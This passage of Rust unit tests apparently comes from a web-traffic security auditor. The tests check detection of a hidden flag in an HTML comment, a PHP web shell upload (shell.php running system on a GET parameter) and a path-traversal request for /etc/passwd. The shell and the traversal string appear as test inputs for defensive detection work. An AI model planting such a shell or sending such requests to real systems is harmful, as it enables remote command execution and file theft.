        let resp_findings = audit_http_transactions(&[resp_txn], 16);
        let Some(flag) = resp_findings
            .iter()
            .find(|f| f.rule == "Hidden Flag in HTML Comment")
        else {
            panic!("expected hidden flag finding");
        };
        assert_eq!(flag.category, WebVulnCategory::InfoLeak);

        let mut up = mk_txn("/upload", "", b"<?php system($_GET['c']); ?>");
        up.method = "POST".to_string();
        up.uploads.push(MultipartFile {
            field_name: "file".to_string(),
            filename: "shell.php".to_string(),
            content_type: "application/octet-stream".to_string(),
            data: b"<?php system($_GET['c']); ?>".to_vec(),
        });
        let up_findings = audit_http_transactions(&[up], 32);
        let rce_count = up_findings
            .iter()
            .filter(|f| f.rule == "RCE Eval/Exec Sink")
            .count();
        assert_eq!(
            rce_count, 1,
            "expected deduped RCE finding: {up_findings:?}"
        );
    }

    #[test]
    fn cancel_flag_stops_web_audit() {
        let cancel = AtomicBool::new(true);
        let txn = mk_txn("/dl", "f=../../../../etc/passwd", b"");
        let findings = audit_http_transactions_cancellable(&[txn], 16, Some(&cancel));
        assert!(findings.is_empty());
    }

    #[test]
    fn multipart_dedup_keeps_post_body_when_extra_occurrence_exists() {
        let mut txn = mk_txn(
            "/upload",
            "",
            b"<?php system($_GET['c']); ?>&extra=<?php system($_GET['c']); ?>",
        );
        txn.method = "POST".to_string();
        txn.uploads.push(MultipartFile {
            field_name: "file".to_string(),
            filename: "shell.php".to_string(),
            content_type: "application/octet-stream".to_string(),
            data: b"<?php system($_GET['c']); ?>".to_vec(),
        });
        let findings = audit_http_transactions(&[txn], 32);
        let rce_locs: Vec<&str> = findings
            .iter()
            .filter(|f| f.rule == "RCE Eval/Exec Sink")
            .map(|f| f.location.as_str())
            .collect();
        assert!(
            rce_locs.contains(&"UploadBody:shell.php") && rce_locs.contains(&"POST Body"),
            "expected both upload and extra POST body hit: {rce_locs:?}"
        );
    }

    #[test]
    fn excerpt_around_handles_multibyte_utf8_boundaries_without_panic() {
        // 40 CJK chars = 120 bytes; byte 100 falls inside a 3-byte UTF-8 char.
        let cjk = "测".repeat(40);
        let ex = find_raw_excerpt(&cjk, "not_present_token");
        assert!(!ex.is_empty());
    }
}
